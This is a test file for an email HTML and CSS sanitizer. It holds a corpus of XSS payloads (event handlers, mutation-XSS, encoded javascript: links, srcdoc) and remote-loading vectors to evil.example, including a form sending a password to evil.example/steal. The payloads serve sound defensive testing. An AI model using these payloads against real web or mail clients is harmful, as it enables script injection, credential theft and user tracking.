import { describe, expect, it } from "vitest";
import { sanitizeCss } from "./css.ts";
import { BLOCKED_IMAGE_PLACEHOLDER, emailDocument, sanitizeEmailHtml } from "./sanitizeHtml.ts";

const NONCE = "n0nceVALUE";
const CID_URL = "data:image/png;base64,iVBORw0KGgo=";
const options = {
  nonce: NONCE,
  resolveCid: (cid: string) => (cid.toLowerCase() === "logo@example.org" ? CID_URL : undefined),
};

function parse(html: string): Document {
  return new DOMParser().parseFromString(`<!doctype html><body>${html}`, "text/html");
}

/** Properties every sanitized output must have, whatever the input. */
function assertSafe(html: string) {
  const doc = parse(html);
  const forbidden = doc.querySelectorAll(
    "script, svg, math, iframe, frame, object, embed, form, input, button, textarea, select, meta, base, link, template, noscript, audio, video, source",
  );
  expect([...forbidden].map((el) => el.tagName)).toEqual([]);
  for (const element of doc.body.querySelectorAll("*")) {
    for (const attribute of element.attributes) {
      const name = attribute.name.toLowerCase();
      const value = attribute.value.replace(/[\s\u0000-\u001f]/g, "").toLowerCase();
      expect(name.startsWith("on"), `event handler ${name}`).toBe(false);
      expect(["srcdoc", "srcset", "formaction", "action", "ping", "background", "xlink:href"]).not.toContain(name);
      if (["href", "src", "action", "data"].includes(name)) {
        expect(value.startsWith("javascript:"), `${name}=${value}`).toBe(false);
        expect(value.startsWith("vbscript:"), `${name}=${value}`).toBe(false);
        if (value.startsWith("data:")) {
          expect(name).toBe("src");
          expect(/^data:image\//.test(value)).toBe(true);
        }
      }
      if (name === "src") {
        expect(/^(https?:)?\/\//.test(value), `remote src ${value}`).toBe(false);
      }
      if (name === "style") {
        expect(/url\((?!"data:image)/.test(value), `style ${value}`).toBe(false);
        expect(value.includes("expression(")).toBe(false);
      }
      if (name === "nonce") {
        expect(element.tagName).toBe("STYLE");
        expect(attribute.value).toBe(NONCE);
      }
    }
    if (element.tagName === "STYLE") {
      const css = element.textContent ?? "";
      expect(/url\((?!"data:image)/i.test(css), css).toBe(false);
      expect(/@import/i.test(css)).toBe(false);
    }
    if (element.tagName === "A" && element.hasAttribute("href")) {
      expect(element.getAttribute("target")).toBe("_blank");
      expect(element.getAttribute("rel")).toBe("noopener noreferrer");
    }
  }
}

const XSS_CORPUS: [string, string][] = [
  ["script tag", "<p>hi</p><script>alert(1)</script>"],
  ["img onerror", "<img src=x onerror=alert(1)>"],
  ["svg onload", "<svg onload=alert(1)><circle r=5></circle></svg>"],
  ["svg animate", '<svg><animate onbegin="alert(1)" attributeName="x" dur="1s"></animate></svg>'],
  ["svg set href", '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text y="20">x</text></a></svg>'],
  ["svg use data", '<svg><use href="data:image/svg+xml,&lt;svg id=x xmlns=http://www.w3.org/2000/svg&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/svg&gt;#x"/></svg>'],
  ["math mglyph mXSS", "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>"],
  ["form math mXSS", "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>"],
  ["math annotation", '<math><annotation-xml encoding="text/html"><img src=x onerror=alert(1)></annotation-xml></math>'],
  ["noscript mXSS", '<noscript><p title="</noscript><img src=x onerror=alert(1)>">'],
  ["nested template", "<template><script>alert(1)</script></template><div>ok</div>"],
  ["style closing mXSS", '<style>a{}</style><style>x{content:"\\3c /style\\3e \\3c img src=x onerror=alert(1)\\3e"}</style>'],
  ["javascript href", '<a href="javascript:alert(1)">x</a>'],
  ["javascript href mixed case and spaces", '<a href="  JaVaScRiPt:alert(1)">x</a>'],
  ["javascript href entities", '<a href="&#106;avascript:alert(1)">x</a>'],
  ["javascript href tab", '<a href="java&#x09;script:alert(1)">x</a>'],
  ["vbscript href", '<a href="vbscript:msgbox(1)">x</a>'],
  ["data html href", '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>'],
  ["data svg img", '<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=">'],
  ["iframe srcdoc", '<iframe srcdoc="<script>alert(1)</script>"></iframe>'],
  ["srcdoc on div", '<div srcdoc="<script>alert(1)</script>">x</div>'],
  ["base href", '<base href="https://evil.example/"><a href="/x">x</a>'],
  ["meta refresh", '<meta http-equiv="refresh" content="0;url=https://evil.example/">'],
  ["link stylesheet", '<link rel="stylesheet" href="https://evil.example/a.css">'],
  ["object data", '<object data="javascript:alert(1)"></object><embed src="https://evil.example/x.swf">'],
  ["form action", '<form action="https://evil.example/steal"><input name=password><button formaction="https://evil.example">go</button></form>'],
  ["css url in style attribute", '<div style="background:url(https://evil.example/track.png)">x</div>'],
  ["css escaped url", '<div style="background-image: u\\72l(https://evil.example/t.png)">x</div>'],
  ["css image-set", '<div style="background-image: image-set(\'https://evil.example/t.png\' 1x)">x</div>'],
  ["css expression", '<div style="width: expression(alert(1))">x</div>'],
  ["style element url and import", "<style>@import url(https://evil.example/a.css); body{background:url('https://evil.example/b.png')}</style><p>x</p>"],
  ["style element escaped import", "<style>@\\69mport 'https://evil.example/a.css';</style>"],
  ["table background", '<table background="https://evil.example/bg.png"><tr><td background="https://evil.example/c.png">x</td></tr></table>'],
  ["srcset", '<img src="cid:logo@example.org" srcset="https://evil.example/a.png 2x">'],
  ["custom element handler", '<x-foo onclick="alert(1)">x</x-foo>'],
  ["details ontoggle", "<details open ontoggle=alert(1)><summary>x</summary></details>"],
  ["body onload", "<body onload=alert(1)><p>x</p></body>"],
  ["video poster", '<video poster="https://evil.example/p.png"><source src="https://evil.example/v.mp4"></video>'],
  ["attribute nonce smuggling", '<div nonce="n0nceVALUE">x</div><style nonce="guess">p{color:red}</style>'],
  ["dom clobbering", '<form id="document"><img name="cookie"></form><a id="location" href="https://ok.example">x</a>'],
  ["comment mXSS", '<!--<img src="--><img src=x onerror=alert(1)//">'],
];

describe("sanitizeEmailHtml: XSS corpus", () => {
  it.each(XSS_CORPUS)("neutralizes %s", (_name, payload) => {
    const { html } = sanitizeEmailHtml(payload, options);
    assertSafe(html);
    expect(html.toLowerCase()).not.toContain("<script");
  });

  it("never lets payload text become markup again (idempotent)", () => {
    for (const [, payload] of XSS_CORPUS) {
      const once = sanitizeEmailHtml(payload, options).html;
      const twice = sanitizeEmailHtml(once, options).html;
      assertSafe(twice);
      expect(parse(twice).body.querySelectorAll("img[onerror], [onload], [onclick]").length).toBe(0);
    }
  });
});

describe("sanitizeEmailHtml: rewrites", () => {
  it("opens links in a new context without opener or referrer", () => {
    const { html } = sanitizeEmailHtml('<a href="https://example.org/a" target="_self" rel="opener">a</a>', options);
    const link = parse(html).querySelector("a")!;
    expect(link.getAttribute("href")).toBe("https://example.org/a");
    expect(link.getAttribute("target")).toBe("_blank");
    expect(link.getAttribute("rel")).toBe("noopener noreferrer");
  });

  it("keeps mailto links", () => {
    const { html } = sanitizeEmailHtml('<a href="mailto:ana@example.org">Ana</a>', options);
    expect(parse(html).querySelector("a")?.getAttribute("href")).toBe("mailto:ana@example.org");
  });

  it("rewrites cid: images to the inline part and records the cid", () => {
    const result = sanitizeEmailHtml('<img src="cid:&lt;Logo@Example.org&gt;" alt="Logo">', options);
    expect(parse(result.html).querySelector("img")?.getAttribute("src")).toBe(CID_URL);
    expect(result.usedCids.has("logo@example.org")).toBe(true);
    expect(result.blockedRemote).toBe(0);
  });

  it("replaces remote images with the placeholder and counts them", () => {
    const result = sanitizeEmailHtml(
      '<img src="https://tracker.example/p.gif" width="1" height="1"><img src="//cdn.example/x.png"><img src="relative.png">',
      options,
    );
    const images = [...parse(result.html).querySelectorAll("img")];
    expect(images.map((image) => image.getAttribute("src"))).toEqual([
      BLOCKED_IMAGE_PLACEHOLDER,
      BLOCKED_IMAGE_PLACEHOLDER,
      BLOCKED_IMAGE_PLACEHOLDER,
    ]);
    expect(images[0]?.getAttribute("width")).toBe("1");
    expect(result.blockedRemote).toBe(3);
  });

  it("keeps inline data images", () => {
    const result = sanitizeEmailHtml('<img src="data:image/png;base64,AAAA">', options);
    expect(parse(result.html).querySelector("img")?.getAttribute("src")).toBe("data:image/png;base64,AAAA");
  });

  it("keeps email CSS, adds the nonce and removes remote URLs", () => {
    const result = sanitizeEmailHtml(
      "<html><head><style>.card{color:#333;background:url(https://evil.example/x.png) no-repeat}</style></head><body><div class=card>x</div></body></html>",
      options,
    );
    const style = parse(result.html).querySelector("style")!;
    expect(style.getAttribute("nonce")).toBe(NONCE);
    expect(style.textContent).toContain(".card{color:#333;background:none no-repeat}");
    expect(result.blockedRemote).toBe(1);
  });

  it("rewrites cid: in CSS", () => {
    const result = sanitizeEmailHtml('<div style="background-image:url(cid:logo@example.org)">x</div>', options);
    expect(parse(result.html).querySelector("div")?.getAttribute("style")).toBe(`background-image:url("${CID_URL}")`);
  });

  it("keeps ordinary formatting", () => {
    const { html } = sanitizeEmailHtml(
      '<table width="600" cellpadding="0" align="center"><tr><td style="padding:8px;color:#123456" bgcolor="#ffffff"><h1>Title</h1><p dir="rtl">مرحبا</p></td></tr></table>',
      options,
    );
    const doc = parse(html);
    expect(doc.querySelector("table")?.getAttribute("width")).toBe("600");
    expect(doc.querySelector("td")?.getAttribute("style")).toBe("padding:8px;color:#123456");
    expect(doc.querySelector("h1")?.textContent).toBe("Title");
    expect(doc.querySelector("p")?.getAttribute("dir")).toBe("rtl");
  });
});

describe("sanitizeCss", () => {
  const css = (input: string) => sanitizeCss(input, { resolveCid: () => undefined });

  it("removes url() however it is written", () => {
    expect(css("background:url( 'https://a.example/x' )")).toBe("background:none");
    expect(css('background:URL("//a.example/x")')).toBe("background:none");
    expect(css("background:\\75\\72\\6c(https://a.example/x)")).toBe("background:none");
    expect(css("background:u/**/rl(https://a.example/x)")).toBe("background:none");
  });

  it("drops @import and image-set and never emits <", () => {
    expect(css("@import 'x.css'; p{color:red}")).toBe(" p{color:red}");
    expect(css("a{b:image-set('x.png' 1x)}")).toBe("a{b:none}");
    expect(css("a{content:'\\3c/style\\3e'}")).not.toContain("<");
  });
});

describe("emailDocument", () => {
  it("wraps the body with a restrictive meta CSP and the nonce", () => {
    const doc = emailDocument("<p>x</p>", { nonce: NONCE });
    const parsed = new DOMParser().parseFromString(doc, "text/html");
    expect(parsed.querySelector('meta[http-equiv="Content-Security-Policy"]')?.getAttribute("content")).toContain(
      "img-src data:",
    );
    expect(parsed.querySelector("head style")?.getAttribute("nonce")).toBe(NONCE);
    expect(parsed.body.innerHTML).toBe("<p>x</p>");
  });
});
